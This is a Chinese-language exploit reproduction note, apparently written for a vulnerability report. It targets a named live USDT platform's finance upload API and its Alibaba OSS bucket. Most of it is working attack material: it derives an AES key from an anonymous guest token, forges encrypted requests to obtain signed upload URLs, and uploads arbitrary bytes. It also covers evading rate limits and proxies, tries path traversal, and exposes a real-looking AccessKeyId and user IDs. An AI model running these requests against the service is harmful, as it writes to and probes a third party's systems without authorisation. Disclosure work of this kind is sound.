# 复现要点（siteCode=30086 / OSS o323f3-30086-ppp / cn-hongkong）

## 0. 前置
- 零账号、零 Cookie、零会话；`token` 头整字段**不发送**。
- python3 + cryptography（或 pycryptodome）；必须直连：`requests(trust_env=False)` / `curl --noproxy '*'`（走平台代理易得假 200 或 TLS 失败）。
- 请求间串行 ≥2.7s 规避限流。
- 实测环境：2026-11-17 23:45–23:47 UTC，python3.13 + cryptography 46.0.5。

## 1. 取匿名 guest token（仅用于派生密钥，不作身份）
```
GET /hall/api/gohal/getSysInfo?siteCode=30086&os_type=4 HTTP/1.1
Host: hngfhnfg.bghbg.com
siteCode: 30086
currency: USDT
language: zh
platformType: 5
x-data-mode: plain
domain: 72vip1.com
```
→ `HTTP 200 {"code":1,...,"data":{"token":"b2e3d672-9d88-47a7-81b4-9d7ffc62054f",...}}`

## 2. 派生加密参数
- `k1 = md5(token + md5hex(token))[2:18]`（16 字符）
- `IV = 5421698523412578`
- `AES-128-CBC + ZeroPadding`，密文 base64（该网关 `x-data-mode: chipher` 即此协议）

## 3. 签发（无 token 头）
```
POST /hall/api/finance/upload/presigned/urls HTTP/1.1
Host: hngfhnfg.bghbg.com
siteCode: 30086
domain: 72vip1.com
platformType: 5
currency: USDT
language: zh
x-data-mode: chipher
Content-Type: text/plain

<base64(AES-128-CBC-ZeroPad({"deviceFingerprint":"qafp155","fileInfos":[{"fileName":"p2.png","fileType":"image/png","fileMD5":"<base64(md5(content))>","fileSize":31}]}))>
```
判据：`HTTP 200`、头 `x-env-go-biz-finance-center: 0`、解密 `{"code":1,"msg":"返回成功","data":[{"objectKey":"external-upload/finance/upload/user-889862416/2686ff83229439820c19c605587e3171.png","path":"/external-upload/...?x-oss-credential=LTAI5tJGbu4ubAvnHEshRGsB%2F20261117%2Fcn-hongkong%2Foss%2Faliyun_v4_request&x-oss-expires=3600&x-oss-signature=4040e4f0...&x-oss-signature-version=OSS4-HMAC-SHA256","headers":{"Content-MD5":"xs+0ri2Jyw9klxHld31OiA==","Content-Type":"image/png","x-oss-forbid-overwrite":"true","x-oss-object-acl":"private"}}]}`

要点：`objectKey` = `external-upload/finance/upload/user-<guest uid>/` + `md5(客户端声明 fileMD5 字符串)` + `.<fileType 后缀>`；回显 STS `AccessKeyId`（无 Secret/SecurityToken），region=cn-hongkong，有效期 3600s。

## 4. 落地 PUT（返回 headers 原样回填，跳过 Content-Length）
```
PUT https://o323f3-30086-ppp.oss-cn-hongkong.aliyuncs.com/external-upload/finance/upload/user-889862416/2686ff83229439820c19c605587e3171.png?x-oss-credential=...&x-oss-date=20261117T234618Z&x-oss-expires=3600&x-oss-signature=4040e4f0...&x-oss-signature-version=OSS4-HMAC-SHA256
Cache-Control: max-age=86400
Content-MD5: xs+0ri2Jyw9klxHld31OiA==
Content-Type: image/png
x-oss-forbid-overwrite: true
x-oss-object-acl: private
x-oss-meta-oss3-content-md5: c6cfb4ae2d89cb0f649711e5777d4e88

body = 31 字节任意内容（本例 "PROOF-I155-B64-..."，非真实 PNG；服务端无图片内容校验）
```
判据链：
1. `HTTP 200`，`ETag="C6CFB4AE2D89CB0F649711E5777D4E88"`（= 本地 md5(body) 大写），`x-oss-request-id: 6AFCE74E22AAFC3936F43452`
2. 同 key 同 body 重投 → `409 FileAlreadyExists`（EC `0026-00000002`）→ 排除假 200，证明对象已存在且不可覆盖
3. 匿名 GET 真实 key → `403 AccessDenied`（x-oss-ec `0003-00000005`）；随机 key → `404`（`0048-00000001`）→ 存在性分叉判定；private ACL 使匿名不可回读

## 5. 阴性对照（用来确认不是「接口随便都应」）
- 同前缀随机 action → `404` / 9B `Not Found`，且无任何 `x-env-*` 响应头
- 发随机假 token 头 → `410099`「已登出」（handler 不认 token 头；token 仅参与派生密钥）→ 正确姿势是不发
- `fileType=text/html`、`image/svg+xml` → `4105100`「仅支持上传图片或视频」
- `siteCode=1565`（他租户）→ `41000` 币种已关闭，未获他租户凭证（租户被 siteCode+currency 绑定）

## 6. 利用边界（为什么只到 medium）
- `objectKey` 前缀锁死为 `external-upload/finance/upload/user-<uid>/`，文件名为 32 位 hex 且无目录段：`fileName`/`fileMD5` 投 `../../cocos/config_data.json` → 仍签成 `md5(该串)+.png`，**无法覆盖 /cocos/、/hall/api/*.json 等前端资源**（内容劫持 goal 此子路径封死）
- `x-oss-forbid-overwrite: true`、`x-oss-object-acl: private` 已进签名不可改 → 不能覆盖、不能公开托管
- 预签名仅含 PUT，不含 DELETE → 无法自行清理对象，测试请用可识别探针并如实记录
- 遗留：网关 `/hall/external-upload/...` 代理读路径返回 gocache `41000`，未取得回读通道

## 7. 陷阱
- `fileMD5` / `Content-MD5` 传 32 位 **hex**：服务端把 hex 原样签进 Content-MD5 → OSS `400 InvalidDigest`，URL 是死的（但仍返回 code:1 与 AKID，容易误判成功）。必须传 `base64(md5(content))`。
- 漏回填 `x-oss-meta-oss3-content-md5` / `x-oss-object-acl` / `x-oss-forbid-overwrite` 任一 → `SignatureDoesNotMatch`。
- `siteCode` 与 `currency` 必须成对；缺 → `410099`，币种关 → `41000`。